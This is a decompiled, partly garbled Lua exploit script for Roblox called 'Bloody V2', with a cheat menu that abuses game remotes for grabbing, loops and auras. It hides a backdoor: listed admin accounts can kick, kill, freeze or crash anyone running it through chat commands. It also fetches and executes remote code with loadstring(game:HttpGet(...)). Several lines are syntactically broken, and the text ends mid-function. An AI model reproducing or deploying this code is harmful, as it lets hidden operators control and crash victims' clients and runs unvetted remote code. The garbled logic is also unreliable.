local Env = getfenv();
local B = {};

if _G.Bloody then
    return;
end;

_G.Bloody = true;

local v1 = game;

local r24 = v1.GetService(v1, "Players");
local v2 = game;
local r25 = v2.GetService(v2, "RunService");
local v3 = game;
local v4 = v3.GetService(v3, "TextChatService");
local v5 = game;
local v6 = v5.GetService(v5, "HttpService");
local v7 = game;
local v8 = v7.GetService(v7, "CoreGui");
local r26 = r24.LocalPlayer;
local v9 = {
    ["lax380"] = true,
    ["fartitutatu11"] = true,
    ["fartitutatu10"] = true,
    ["fartitutatu"] = true
};
local v10 = v9;
local v11 = {
    ["76rgoyf"] = true,
    ["sculzy0"] = true,
    ["faniuet_v2"] = true,
    ["Iven_EGA12345678910"] = true
};
local v12 = d;
local v13 = {
    ["1L0L0L1L1L0"] = true,
    ["78cvzl"] = true,
    ["RandomHubBestHubFrFr"] = true,
    ["ratwowee"] = true,
    ["MSKCNCHEN_TH"] = true,
    ["SuPraa006"] = true,
    ["SDaxio_YouTuBe"] = true,
    ["c422_buga"] = true,
    ["imbadsorryai"] = true,
    ["slynicolas"] = true,
    ["99nightsproyay0"] = true,
    ["SlendxNT"] = true,
    ["Nyxal_XK"] = true,
    ["EchoX0r"] = true,
    ["guy902i2i2i2"] = true,
    ["John_Run12"] = true,
    ["Leyovsruig"] = true,
    ["skylinejx"] = true,
    ["CATLORD_CATLORD"] = true,
    ["0o0_ooooo00"] = true,
    ["Posuu_verified"] = true,
    ["Andrei_Gamer9911"] = true,
    ["LeVraiSDaxio"] = true,
    ["ALB200077777"] = true,
    ["ALB200077786"] = true,
    ["Thunch6345"] = true,
    ["Starspan8817"] = true,
    ["ARTAG_096"] = true,
    ["merlet33"] = true,
    ["Test002533533"] = true,
    ["leyovsruig"] = true,
    ["Betterthanyou_HD34"] = true,
    ["dinner4you"] = true,
    ["Iam_susDav10"] = true,
    ["Sugano9"] = true,
    ["Ali0192938"] = true,
    ["51531a4409"] = true,
    ["R4v3en0"] = true,
    ["CannibalAteU"] = true,
    ["NotHackerNP"] = true,
    ["Alessio_70800"] = true,
    ["du1234seq"] = true,
    ["YaUnGaLa"] = true,
    ["yyyyiyyyy7"] = true,
    ["appleenjoyer22"] = true,
    ["deprivationist"] = true,
    ["SigmaBoySkibidi_1041"] = true,
    ["Chl0eoff"] = true,
    ["ChloGrowAGarden"] = true,
    ["NICOWEZEL"] = true,
    ["NICONREAL"] = true,
    ["Ssts_DiluX20"] = true,
    ["bigburburman"] = true,
    ["sebastien97546"] = true,
    ["egcua"] = true,
    ["Rip_BotiTT"] = true,
    ["aseru011"] = true,
    ["Time_gotgas"] = true,
    ["Lz00rkazL"] = true,
    ["SstS_DiluX"] = true,
    ["storebrorthor"] = true,
    ["MEKA_CT"] = true,
    ["reddia81"] = true,
    ["Hdhahbsvvfss"] = true,
    ["Aexe009"] = true,
    ["storebroro"] = true,
    ["Ergerge771"] = true,
    ["ergerg7711"] = true,
    ["ItzDieselChillz0"] = true,
    ["Bored_hi7"] = true,
    ["megamouline2"] = true,
    ["bored_hi7"] = true,
    ["roblox_user_2587496894"] = true,
    ["GeoNovad"] = true,
    ["Smokeybrosmk"] = true,
    ["FOM515911_1"] = true,
    ["L0Xer68"] = true,
    ["XXAUBREY_StormxX2009"] = true,
    ["nuhsmacker27"] = true,
    ["wavdealer3"] = true,
    ["2yr_Mn"] = true,
    ["7456493"] = true,
    ["5p5j6a71"] = true,
    ["Ulquiorra1714"] = true,
    ["NotACorporateSpy"] = true,
    ["otogokura"] = true,
    ["sasukattaque"] = true,
    ["ldyugod12"] = true,
    ["BoxByDaron"] = true,
    ["nahnoah8"] = true,
    ["AstralQuantassz"] = true,
    ["like_mastergiooo"] = true,
    ["llookolkoklokollollk"] = true,
    ["KrNo_O1"] = true,
    ["Mlni9"] = true,
    ["cipho00"] = true,
    ["Geroinchik_qp"] = true,
    ["lvma0ry"] = true,
    ["se8rsa"] = true,
    ["ddelonb"] = true,
    ["ebo_l"] = true,
    ["vortx_xr"] = true,
    ["Artur41414"] = true,
    ["RobloxRobotYT2020"] = true,
    ["z_zeusx1"] = true,
    ["jxst_Kinga"] = true,
    ["sol_z414"] = true,
    ["Battletouille"] = true,
    ["leitogamer05"] = true,
    ["wtfcharm"] = true,
    ["Benja280812"] = true,
    ["FrankGravyCat"] = true,
    ["MiloRitix"] = true,
    ["PhantomSweatt"] = true,
    ["guard1an41"] = true,
    ["440006853"] = true,
    ["BaumarktBoi"] = true,
    ["RafCamom"] = true,
    ["ihbehdbsm"] = true,
    ["coolmankjm"] = true,
    ["csh81017"] = true,
    ["Genesis_881209"] = true,
    ["MANDU_0422ll"] = true,
    ["YongjunLover"] = true
};
local v14 = v10[r26.Name];
local v15 = v14;

if v14 then
    d = d;
    
    if not v14 then
        return;
    end;
    
    local function r27(arg1_2, ...)
        h = arg1_2;
        
        if v10[h] then
            return "superadmin";
        end;
        
        if v11[h] then
            return "admin";
        end;
        
        if v13[h] then
            return "allowed";
        end;
        
        return "user"; 
    end;
    
    role = r27(r26.Name);
    spin = false;
    spinTarget = nil;
    loopKill = false;
    loopKillTarget = nil;
    frozen = false;
    v = v4.TextChannels;
    
    r28 = v.WaitForChild(v, "RBXGeneral");
    addOwnerTag = function(arg1_3, ...)
        h = arg1_3;
        
        if not h.Character then
            return;
        end;
        
        d = h.Character;
        
        e = d.WaitForChild(d, "Head", 5);
        
        if not e then
            return;
        end;
        
        if e.FindFirstChild(e, "OwnerTag") then
            return;
        end;
        
        v1 = Instance.new("BillboardGui");
        
        v1.Name = "OwnerTag";
        v1.Size = UDim2.new(0, 200, 0, 50);
        v1.StudsOffset = Vector3.new(0, 3, 0);
        v1.AlwaysOnTop = true;
        v1.Parent = e;
        u = Instance.new("TextLabel");
        u.Size = UDim2.new(1, 0, 1, 0);
        u.BackgroundTransparency = 1;
        u.Text = "Owner (BloodyV2)";
        u.TextColor3 = Color3.fromRGB(255, 0, 0);
        u.TextStrokeTransparency = 0.5;
        u.TextScaled = true;
        u.Font = Enum.Font.GothamBold;
        u.Parent = v1;
        
        return; 
    end;
    c = role == "admin" or role == "allowed";
    d = d;
    
    if c then
        iK = r24;
        M = iK[2];
        K = iK[3];
        
        for K, iK in ipairs(iK.GetPlayers(iK)) do
            c = K;
            r29 = iK;
            L = v10[r29.Name];
            
            if L then
                if r29.Character then
                    addOwnerTag(r29);
                end;
                
                L = r29.CharacterAdded;
                
                L.Connect(L, function(...)
                    wait(0.5);
                    
                    addOwnerTag(r29);
                    
                    return; 
                end);
            end; 
        end;
        
        c = r24.PlayerAdded;
        
        c.Connect(c, function(arg1_4, ...)
            r30 = arg1_4;
            d = v10[r30.Name];
            
            if d then
                d = r30.CharacterAdded;
                
                d.Connect(d, function(...)
                    wait(0.5);
                    
                    addOwnerTag(r30);
                    
                    return; 
                end);
            end;
            
            return; 
        end);
    end;
    
    sendToChat = function(arg1_5, ...)
        d = r28;
        
        d.SendAsync(d, arg1_5);
        
        return; 
    end;
    toggleBlock = function(arg1_6, arg2_6, ...)
        d = arg1_6.Character;
        u = d and d.FindFirstChild(d, "HumanoidRootPart");
        
        if not u then
            return;
        end;
        
        if arg2_6 then
            
            g = u.FindFirstChild(u, "Block");
            
            if not g then
                
                v2 = Instance.new("BodyVelocity");
                
                v2.Name = "Block";
                v2.MaxForce = Vector3.new(math.huge, math.huge, math.huge);
                v2.Velocity = Vector3.zero;
                
                g = u;
                
                v2.Parent = g;
            end;
        else
            
            v2 = u.FindFirstChild(u, "Block");
            
            if v2 then
                v2.Destroy(v2);
            end;
            
            return;
        end; 
    end;
    
    local function r31(arg1_7, arg2_7, ...)
        h = arg1_7;
        e = arg2_7;
        
        if h == "superadmin" then
            return e ~= "superadmin";
        end;
        
        v1 = r16;
        
        if h == "admin" then
            v1 = e == "allowed";
            
            if v1 then
                return v1;
            else
                g = e == "user";
            end;
        end;
        
        return false; 
    end;
    
    local function r32(arg1_8, arg2_8, ...)
        v1 = r16;
        h = arg1_8;
        e = arg2_8;
        
        if h == "superadmin" then
            v1 = e == "admin";
            
            if v1 then
                return v1;
            else
                g = e == "allowed" or e == "user";
                d = h == g;
            end;
        end;
        
        v1 = r16;
        
        if h == "admin" then
            v1 = e == "allowed";
            
            if v1 then
                return v1;
            else
                g = e == "user";
            end;
        end;
        
        return false; 
    end;
    
    getTargetPlayer = function(arg1_9, arg2_9, ...)
        e = arg2_9;
        
        if not e or #e < 3 then
            return nil;
        end;
        
        e = e.lower(e);
        v9 = r24;
        v4 = {
            v9.GetPlayers(v9)
        };
        v2 = v9[3];
        
        for v2, v4 in v9[1], ipairs(k(v4)) do
            v9 = v2;
            g = v4.Name;
            
            j = g.lower(g);
            
            if j.sub(j, 1, #e) == e then
                if r31(r27(arg1_9.Name), r27(v4.Name)) then
                    return v4;
                else
                end;
            end; 
        end;
        
        return nil; 
    end;
    broadcastBloody = function(...)
        sendToChat("\xf0\x9f\xa9\xb8 Bloody \xf0\x9f\xa9\xb8");
        
        return; 
    end;
    
    local function r33(arg1_10, ...)
        h = arg1_10;
        frozen = h;
        e = r26.Character;
        
        if not e then
            return;
        end;
        
        v1 = e.FindFirstChildOfClass(e, "Humanoid");
        v2 = r16;
        u = e.FindFirstChild(e, "HumanoidRootPart");
        
        if v1 then
            if h then
                v1.WalkSpeed = 0;
                v1.JumpPower = 0;
            else
                v1.WalkSpeed = 16;
                v1.JumpPower = 50;
            end;
        end;
        
        if u then
            v2 = arg1_10;
            
            u.Anchored = v2;
        end;
        
        return; 
    end;
    
    v4.OnIncomingMessage = function(arg1_11, ...)
        h = arg1_11;
        e = h.TextSource;
        
        if not e then
            return;
        end;
        
        d = r24;
        
        v1 = d.GetPlayerByUserId(d, e.UserId);
        
        if not v1 then
            return;
        end;
        
        u = r27(v1.Name);
        
        if u == "allowed" or u == "user" then
            return;
        end;
        
        v2 = h.Text or "";
        v9 = {};
        R = {
            v2.gmatch(v2, "%S+")
        };
        
        j = v2.gmatch(v2, "%S+");
        R = R[2];
        
        v4 = j(R, R[3]);
        
        while v4 do
            
            P = j(R, R[3]);
            
            table.insert(v9, P); 
        end;
        
        if #v9 < 1 then
            return;
        end;
        
        v4 = v9[1];
        
        j = v4.lower(v4);
        
        if j == "!reveal" then
            d = R[1];
            
            if u == "superadmin" or u == "admin" then
                if r32(u, role) then
                    broadcastBloody();
                end;
            end;
            
            return;
        end;
        
        if #v9 < 2 then
            return;
        end;
        
        P = getTargetPlayer(v1, v9[2]);
        
        if j == "!chat" then
            if #v9 < 3 then
                return;
            end;
            
            if P == r26 then
                sendToChat(table.concat(v9, " ", 3));
            end;
        else
            if j == "!kick" then
                R = P == r26;
                
                if R then
                    R = r26;
                    
                    R.Kick(R, "Kicked by " .. v1.Name);
                end;
            else
                if j == "!kill" then
                    if P == r26 then
                        X = r26.Character;
                        
                        if X then
                            X = r26.Character;
                            
                            R = X.FindFirstChildOfClass(X, "Humanoid");
                        end;
                        
                        d = R[1];
                        
                        if X then
                            X.Health = 0;
                        end;
                    end;
                else
                    if j == "!bring" then
                        if P == r26 then
                            X = r26.Character;
                            R = X;
                            
                            if X then
                                X = r26.Character;
                                
                                R = X.FindFirstChild(X, "HumanoidRootPart");
                            end;
                            
                            N = v1.Character;
                            H = R[1];
                            
                            if N then
                                N = v1.Character;
                                
                                H = N.FindFirstChild(N, "HumanoidRootPart");
                            end;
                            
                            if R then
                                X = N;
                            end;
                            
                            d = R[1];
                            
                            if R then
                                R.CFrame = H.CFrame + Vector3.new(0, 0, -3);
                                
                                toggleBlock(r26, true);
                                
                                task.delay(1, function(...)
                                    toggleBlock(r26, false);
                                    
                                    return; 
                                end);
                            end;
                        end;
                    else
                        if j == "!spin" then
                            H = r26;
                            
                            if P == H then
                                spin = true;
                                
                                H = d.GetPlayerByUserId(d, e.UserId);
                                spinTarget = H;
                            end;
                        else
                            if j == "!unspin" then
                                if P == r26 then
                                    spin = false;
                                    spinTarget = nil;
                                end;
                            else
                                if j == "!loopkill" then
                                    v12 = r26;
                                    
                                    if P == v12 then
                                        loopKill = true;
                                        
                                        v12 = d.GetPlayerByUserId(d, e.UserId);
                                        loopKillTarget = v12;
                                    end;
                                else
                                    if j == "!unloopkill" then
                                        if P == r26 then
                                            loopKill = false;
                                            loopKillTarget = nil;
                                        end;
                                    else
                                        if j == "!freeze" then
                                            if P == r26 then
                                                r33(true);
                                            end;
                                        else
                                            if j == "!unfreeze" then
                                                if P == r26 then
                                                    r33(false);
                                                end;
                                            else
                                                if j == "!setfps" then
                                                    if #v9 < 3 then
                                                        return;
                                                    end;
                                                    
                                                    if P == r26 then
                                                        
                                                        v14 = tonumber(v9[3]);
                                                        
                                                        if v14 then
                                                            f = v14 > 0;
                                                        end;
                                                        
                                                        d = R[1];
                                                        
                                                        if v14 then
                                                            setfpscap(v14);
                                                        end;
                                                    end;
                                                else
                                                    if v4.lower(v4) == "!crash" then
                                                        if getTargetPlayer(v1, v4) == r26 then
                                                            while true do
                                                                Instance.new("Part").Parent = workspace; 
                                                            end;
                                                        end;
                                                    end;
                                                    
                                                    return;
                                                end;
                                            end;
                                        end;
                                    end;
                                end;
                            end;
                        end;
                    end;
                end;
            end;
        end; 
    end;
    
    K = r25.Heartbeat;
    
    K.Connect(K, function(...)
        if spin and spinTarget then
            h = r26.Character;
            h = h and h.FindFirstChild(h, "HumanoidRootPart");
            
            if h then
                e = spinTarget.Character;
                e = e and e.FindFirstChild(e, "HumanoidRootPart");
                
                if e then
                    v1 = tick() * 2;
                    
                    h.CFrame = e.CFrame * CFrame.new(math.cos(v1) * 8, 2, math.sin(v1) * 8);
                end;
            end;
        end;
        
        if loopKill and loopKillTarget then
            h = r26.Character;
            
            if h then
                
                e = h.FindFirstChildOfClass(h, "Humanoid");
                
                if e then
                    g = e.Health > 0;
                end;
                
                if e then
                    e.Health = 0;
                end;
            end;
        end;
        
        return; 
    end);
    
    L = game;
    
    loadstring(L.HttpGet(L, "https://raw.githubusercontent.com/BloodyV2/BloodyScript/refs/heads/main/LoadSystem.txt", true))();
    
    L = game;
    r34 = loadstring(L.HttpGet(L, "https://sirius.menu/rayfield"))();
    K = game;
    
    r35 = K.GetService(K, "UserInputService");
    L = game;
    r36 = L.GetService(L, "Debris");
    G = game;
    r37 = G.GetService(G, "ReplicatedStorage");
    dK = game;
    mK = d;
    Workspace = dK.GetService(dK, "Workspace");
    oK = r26.Character;
    dK = oK;
    
    if oK then
        d = d;
        r38 = oK;
        dK = r38;
        
        humanoidRootPart = dK.WaitForChild(dK, "HumanoidRootPart");
        dK = r38;
        humanoid = dK.WaitForChild(dK, "Humanoid");
        camera = Workspace.CurrentCamera;
        
        camera.CameraType = Enum.CameraType.Custom;
        r26.CameraMode = Enum.CameraMode.Classic;
        
        OK = Workspace;
        BackPack = OK.WaitForChild(OK, r26.Name .. "SpawnedInToys");
        OK = r37;
        GrabEvents = OK.WaitForChild(OK, "GrabEvents");
        OK = GrabEvents;
        SetNetworkOwner = OK.WaitForChild(OK, "SetNetworkOwner");
        OK = GrabEvents;
        DestroyGrabLine = OK.WaitForChild(OK, "DestroyGrabLine");
        OK = GrabEvents;
        CreateGrabLine = OK.WaitForChild(OK, "CreateGrabLine", 3);
        OK = r37;
        MenuToys = OK.WaitForChild(OK, "MenuToys");
        OK = MenuToys;
        SpawnToyRF = OK.WaitForChild(OK, "SpawnToyRemoteFunction");
        OK = MenuToys;
        DestroyToyRF = OK.FindFirstChild(OK, "DestroyToy");
        OK = r37;
        CharacterEvents = OK.WaitForChild(OK, "CharacterEvents");
        OK = CharacterEvents;
        RagdollRemote = OK.WaitForChild(OK, "RagdollRemote");
        OK = CharacterEvents;
        Struggle = OK.WaitForChild(OK, "Struggle");
        StickyEvent = r37.PlayerEvents.StickyPartEvent;
        ZK = r34;
        Window = ZK.CreateWindow(ZK, {
            ["Name"] = "\xf0\x9f\xa9\xb8 Bloody V2 \xf0\x9f\xa9\xb8 [PREMIUM]",
            ["Icon"] = 0,
            ["LoadingTitle"] = "\xf0\x9f\xa9\xb8 Bloody V2 \xf0\x9f\xa9\xb8 [PREMIUM]",
            ["LoadingSubtitle"] = "by Bloody",
            ["ShowText"] = "test",
            ["Theme"] = {
                ["TextColor"] = Color3.fromRGB(240, 240, 240),
                ["Background"] = Color3.fromRGB(10, 10, 10),
                ["Topbar"] = Color3.fromRGB(10, 10, 10),
                ["Shadow"] = Color3.fromRGB(255, 50, 50),
                ["NotificationBackground"] = Color3.fromRGB(10, 10, 10),
                ["NotificationActionsBackground"] = Color3.fromRGB(230, 230, 230),
                ["TabBackground"] = Color3.fromRGB(10, 10, 10),
                ["TabStroke"] = Color3.fromRGB(255, 50, 50),
                ["TabBackgroundSelected"] = Color3.fromRGB(255, 50, 50),
                ["TabTextColor"] = Color3.fromRGB(240, 240, 240),
                ["SelectedTabTextColor"] = Color3.fromRGB(50, 50, 50),
                ["ElementBackground"] = Color3.fromRGB(10, 10, 10),
                ["ElementBackgroundHover"] = Color3.fromRGB(50, 50, 50),
                ["SecondaryElementBackground"] = Color3.fromRGB(10, 10, 10),
                ["ElementStroke"] = Color3.fromRGB(255, 50, 50),
                ["SecondaryElementStroke"] = Color3.fromRGB(10, 10, 10),
                ["SliderBackground"] = Color3.fromRGB(10, 10, 10),
                ["SliderProgress"] = Color3.fromRGB(10, 10, 10),
                ["SliderStroke"] = Color3.fromRGB(255, 50, 50),
                ["ToggleBackground"] = Color3.fromRGB(10, 10, 10),
                ["ToggleEnabled"] = Color3.fromRGB(0, 255, 0),
                ["ToggleDisabled"] = Color3.fromRGB(255, 0, 0),
                ["ToggleEnabledStroke"] = Color3.fromRGB(10, 10, 10),
                ["ToggleDisabledStroke"] = Color3.fromRGB(10, 10, 10),
                ["ToggleEnabledOuterStroke"] = Color3.fromRGB(255, 50, 50),
                ["ToggleDisabledOuterStroke"] = Color3.fromRGB(255, 50, 50),
                ["DropdownSelected"] = Color3.fromRGB(10, 10, 10),
                ["DropdownUnselected"] = Color3.fromRGB(10, 10, 10),
                ["InputBackground"] = Color3.fromRGB(10, 10, 10),
                ["InputStroke"] = Color3.fromRGB(255, 50, 50),
                ["PlaceholderColor"] = Color3.fromRGB(10, 10, 10)
            },
            ["ToggleUIKeybind"] = "M",
            ["DisableRayfieldPrompts"] = false,
            ["DisableBuildWarnings"] = false,
            ["ConfigurationSaving"] = {
                ["Enabled"] = true,
                ["FolderName"] = nil,
                ["FileName"] = "Bloody V2"
            },
            ["Discord"] = {
                ["Enabled"] = true,
                ["Invite"] = "bpMXbpCkcB",
                ["RememberJoins"] = true
            },
            ["KeySystem"] = false,
            ["KeySettings"] = {
                ["Title"] = "Bloody V2 [PREMIUM]",
                ["Subtitle"] = "Key System",
                ["Note"] = "Premium Edition",
                ["FileName"] = "Key",
                ["SaveKey"] = false,
                ["GrabKeyFromSite"] = true,
                ["Key"] = {
                    "a"
                }
            }
        });
        ZK = Window;
        MainTab = ZK.CreateTab(ZK, "Player", 7743871002);
        ZK = Window;
        invTab = ZK.CreateTab(ZK, "Invincibility", 7734056608);
        ZK = Window;
        GrabLinesTab = ZK.CreateTab(ZK, "Grab & Lines", 7485051715);
        ZK = Window;
        LoopTab = ZK.CreateTab(ZK, "Loop", 7734058599);
        ZK = Window;
        AuraTab = ZK.CreateTab(ZK, "Auras", 7733666258);
        ZK = Window;
        ExplosionTab = ZK.CreateTab(ZK, "Explosions", 17837704089);
        ZK = Window;
        ServerTab = ZK.CreateTab(ZK, "Server", "earth");
        ZK = Window;
        MiscTab = ZK.CreateTab(ZK, "Misc", 7733916988);
        ZK = Window;
        FunTab = ZK.CreateTab(ZK, "Fun", "smile");
        ZK = Window;
        FormTab = ZK.CreateTab(ZK, "Body Form [BETA]", "hand");
        ZK = Window;
        KeybindTab = ZK.CreateTab(ZK, "Keybind", 11710306232);
        ZK = Window;
        VisualTab = ZK.CreateTab(ZK, "Visual", 7733774602);
        waitTime = function(arg1_12, ...)
            h = arg1_12;
            
            e = tick();
            d = tick() - e >= h;
            d = r25.Heartbeat;
            
            d.Wait(d);
            
            if tick() - e >= h then
                return;
            end; 
        end;
        ZK = r26;
        r39 = ZK.WaitForChild(ZK, "InPlot");
        GetOwnedPlot = function(...)
            d = workspace;
            
            h = d.WaitForChild(d, "Plots", 5);
            
            if not h then
                return nil;
            end;
            
            for e = 1, 5 do
                
                v4 = h.FindFirstChild(h, "Plot" .. e);
                
                if v4 then
                    
                    j = v4.FindFirstChild(v4, "PlotSign");
                    
                    if j then
                        N = 12870616471401;
                        
                        R = j.FindFirstChild(j, r16[r15("\x98\xd7}\xe2O\xf2\xfd\xa0\x8b:\xbf\x97\xdcoB", N)]);
                        
                        if R then
                            N = R.GetChildren;
                            X = {
                                N(R)
                            };
                            P = N[2];
                            H = N[3];
                            
                            for H, v15 in ipairs(k("ipairs")) do
                                N = H;
                                
                                if v15.IsA(v15, "StringValue") and v15.Value == r26.Name then
                                    return e;
                                else
                                    
                                end; 
                            end;
                        end;
                    end;
                end; 
            end;
            
            return nil; 
        end;
        getAllPalletFolders = function(...)
            h = {};
            d = workspace;
            
            e = d.FindFirstChild(d, r26.Name .. "SpawnedInToys");
            
            if e then
                table.insert(h, e);
            end;
            
            d = GetOwnedPlot;
            
            v1 = d();
            
            if v1 then
                d = workspace;
                
                u = d.FindFirstChild(d, "PlotItems");
                
                if u then
                    
                    v2 = u.FindFirstChild(u, "Plot" .. v1);
                    
                    if v2 then
                        table.insert(h, v2);
                    end;
                end;
            end;
            
            return h; 
        end;
        getCurrentSpawnFolder = function(...)
            e = r16;
            h = "Value";
            
            if r39[h] then
                
                h = GetOwnedPlot();
                
                if not h then
                    return nil;
                end;
                
                d = workspace;
                
                e = d.FindFirstChild(d, "PlotItems");
                
                if e then
                    return e.FindFirstChild(e, "Plot" .. h);
                end;
                
                return nil;
            end;
            
            d = workspace;
            
            h = d.FindFirstChild(d, r26.Name .. "SpawnedInToys");
            d = not h;
            
            if d then
                d = workspace;
                
                h = d.WaitForChild(d, r26.Name .. "SpawnedInToys", 15);
            end;
            
            return h; 
        end;
        canSpawn = function(...)
            if r39.Value then
                return GetOwnedPlot() ~= nil;
            end;
            
            return true; 
        end;
        
        getgenv().Whitelist = getgenv().Whitelist or ;
        
        d = d;
        
        getgenv().WhitelistEnabled = getgenv().WhitelistEnabled ~= false;
        
        if getgenv().WL_FriendsEnabled == nil then
            getgenv().WL_FriendsEnabled = false;
        end;
        
        local function r40(arg1_13, ...)
            h = arg1_13;
            
            if not h then
                return;
            end;
            
            e = getgenv().WL_FriendsEnabled;
            g = "getgenv";
            
            if e then
                e = r26;
                
                g = e.IsFriendsWith(e, h.UserId);
            end;
            
            if g then
                return true;
            end;
            
            if getgenv().WhitelistEnabled then
                return getgenv().Whitelist[h.Name] == true;
            end;
            
            return false; 
        end;
        
        WL_add = function(arg1_14, ...)
            h = arg1_14;
            
            if h then
                g = h ~= r26.Name;
            end;
            
            if h then
                getgenv().Whitelist[h] = true;
                
                WL_refresh();
            end;
            
            return; 
        end;
        
        local function r41(arg1_15, ...)
            h = arg1_15;
            
            if h then
                getgenv().Whitelist[h] = nil;
                
                WL_refresh();
            end;
            
            return; 
        end;
        
        WL_optionText = function(arg1_16, ...)
            h = arg1_16;
            
            return string.format("\xf0\x9f\x91\xa4 @%s (%s)", h.Name, h.DisplayName or ""); 
        end;
        WL_buildPlayers = function(...)
            h = {};
            u = r24;
            u = "ipairs";
            
            for v1, v9 in ipairs(u.GetPlayers(u)) do
                v2 = v1;
                
                if v9 ~= r26 then
                    table.insert(h, WL_optionText(v9));
                end; 
            end;
            
            table.sort(h);
            
            return h; 
        end;
        WL_buildWhitelist = function(...)
            h = {};
            v2 = "Whitelist";
            u = getgenv()[v2];
            v1 = v2[3];
            u = v2[1];
            
            for v1, v9 in u, pairs(u) do
                if v9 then
                    table.insert(h, string.format("\xf0\x9f\x91\xa4 @%s", v1));
                end; 
            end;
            
            table.sort(h);
            
            return h; 
        end;
        
        local function r42(arg1_17, ...)
            h = arg1_17;
            
            if not h then
                return nil;
            end;
            
            return h.match(h, "@([%w_]+)"); 
        end;
        
        fK = Window;
        
        WhitelistTab = fK.CreateTab(fK, "Whitelist", 10723433811);
        fK = WhitelistTab;
        
        fK.CreateLabel(fK, "WHITELIST", "check");
        
        fK = WhitelistTab;
        
        fK.CreateToggle(fK, {
            ["Name"] = "Auto-Whitelist Friend   \t<font face=\"GothamBlack\" color=\"rgb(255,255,0)\">WHITELIST</font>    <font face=\"GothamBlack\" color=\"rgb(0,200,255)\">AUTO</font>\t<font face=\"GothamBlack\" color=\"rgb(45,255,78)\">FRIEND</font>",
            ["CurrentValue"] = getgenv().WL_FriendsEnabled,
            ["Flag"] = "WL_AutoFriends",
            ["Callback"] = function(arg1_18, ...)
                getgenv().WL_FriendsEnabled = arg1_18;
                
                return; 
            end
        });
        
        fK = WhitelistTab;
        
        fK.CreateSection(fK, "Others Player");
        
        fK = WhitelistTab;
        
        fK.CreateDropdown(fK, {
            ["Name"] = "Select Player",
            ["Options"] = WL_buildPlayers(),
            ["CurrentOption"] = {},
            ["MultipleOptions"] = false,
            ["Flag"] = "WL_Add_Select",
            ["Callback"] = function(arg1_19, ...)
                
                r43 = r42(arg1_19[1]);
                
                return; 
            end
        });
        
        fK = WhitelistTab;
        
        fK.CreateButton(fK, {
            ["Name"] = "Add to whitelist",
            ["Callback"] = function(...)
                if r43 and not getgenv().Whitelist[r43] then
                    WL_add(r43);
                end;
                
                return; 
            end
        });
        
        fK = WhitelistTab;
        
        fK.CreateDropdown(fK, {
            ["Name"] = "Whitelisted Players",
            ["Options"] = WL_buildWhitelist(),
            ["CurrentOption"] = {},
            ["MultipleOptions"] = false,
            ["Flag"] = "WL_List",
            ["Callback"] = function(arg1_20, ...)
                
                r44 = r42(arg1_20[1]);
                
                return; 
            end
        });
        
        fK = WhitelistTab;
        
        fK.CreateButton(fK, {
            ["Name"] = "Remove selected",
            ["Callback"] = function(...)
                if r44 and getgenv().Whitelist[r44] then
                    r41(r44);
                end;
                
                return; 
            end
        });
        
        fK = WhitelistTab;
        
        fK.CreateToggle(fK, {
            ["Name"] = "Enable Whitelist\t  <font face=\"GothamBlack\" color=\"rgb(255,255,0)\">WHITELIST</font>",
            ["CurrentValue"] = getgenv().WhitelistEnabled,
            ["Flag"] = "WL_Enable",
            ["Callback"] = function(arg1_21, ...)
                getgenv().WhitelistEnabled = arg1_21;
                
                return; 
            end
        });
        
        fK = WhitelistTab;
        
        fK.CreateParagraph(fK, {
            ["Title"] = "What does this whitelist affect ?",
            ["Content"] = "The whitelist affects all <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">AURAS</font>, and <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">LOOPS ALL</font>"
        });
        
        WL_refresh = function(...)
            d = WL_AddDD;
            
            if d then
                d = WL_AddDD;
                
                d.Refresh(d, WL_buildPlayers());
            end;
            
            d = WL_ListDD;
            
            if d then
                d = WL_ListDD;
                
                d.Refresh(d, WL_buildWhitelist());
            end;
            
            return; 
        end;
        fK = r24.PlayerAdded;
        
        fK.Connect(fK, function(...)
            task.wait(0.5);
            
            WL_refresh();
            
            return; 
        end);
        
        fK = r24.PlayerRemoving;
        
        fK.Connect(fK, function(...)
            task.wait(0.5);
            
            WL_refresh();
            
            return; 
        end);
        
        fK = Window;
        InfoTab = fK.CreateTab(fK, "Information", 4483362458);
        GetPartOwner = function(arg1_22, ...)
            h = arg1_22;
            
            if not h or not h.Parent then
                return nil;
            end;
            
            e = h.FindFirstChild(h, "PartOwner");
            
            if e then
                
                g = e.IsA(e, "StringValue");
            end;
            
            if e then
                return e.Value;
            end;
            
            return nil; 
        end;
        notify = function(arg1_23, arg2_23, ...)
            r45 = arg1_23;
            r46 = arg2_23;
            
            pcall(function(...)
                local o = {
                    o[1],
                    o[2],
                    o[3],
                    185,
                    184
                };
                
                if B[o[1]] and B[o[1]].Notify then
                    143.PivotTo(143, CFrame.new(-9999, -99999999, -9999));
                    
                    if 95 then
                        95.PivotTo(95, CFrame.new(-9999, -99999999, -9999));
                    end;
                    
                    task.wait(2);
                    v1.CFrame = CFrame.new(-86.8966, -10.1004, 7.777);
                    
                    return;
                end;
                
                return; 
            end);
            
            return; 
        end;
        
        local function r47(arg1_24, ...)
            h = arg1_24;
            v1 = 143[3];
            
            for v1, v9 in 143[1], ipairs(h) do
                if v9 then
                    v4 = typeof(v9) == "RBXScriptConnection";
                end;
                
                if v9 then
                    v9.Disconnect(v9);
                end;
                
                h[v1] = nil; 
            end;
            
            return; 
        end;
        
        DisableCollisions = function(arg1_25, ...)
            h = arg1_25;
            v2 = h.GetDescendants;
            u = {
                v2(h)
            };
            v1 = v2[3];
            u = v2[1];
            
            for v1, v9 in u, ipairs(k(u)) do
                v2 = v1;
                
                if v9.IsA(v9, "BasePart") then
                    v9.CanCollide = false;
                end; 
            end;
            
            return; 
        end;
        setNoCollideChar = function(arg1_26, ...)
            h = arg1_26;
            v2 = h.GetDescendants;
            u = {
                v2(h)
            };
            v1 = v2[3];
            e = v2[2];
            
            for v1, v9 in ipairs(k("ipairs")) do
                v2 = v1;
                
                if v9.IsA(v9, "BasePart") then
                    v9.CanCollide = false;
                end; 
            end;
            
            return; 
        end;
        ChangeCollision = function(arg1_27, ...)
            r48 = arg1_27;
            
            pcall(function(...)
                local o = {
                    o[1],
                    o[2],
                    250
                };
                
                d = workspace;
                e = B[o[1]];
                
                h = d.FindFirstChild(d, "Map");
                
                if not h then
                    return;
                end;
                
                e = h.FindFirstChild(h, "AlwaysHereTweenedObjects");
                
                if not e then
                    return;
                end;
                
                v1 = e.FindFirstChild(e, "Ocean");
                
                if not v1 then
                    return;
                end;
                
                u = v1.FindFirstChild(v1, "Object");
                
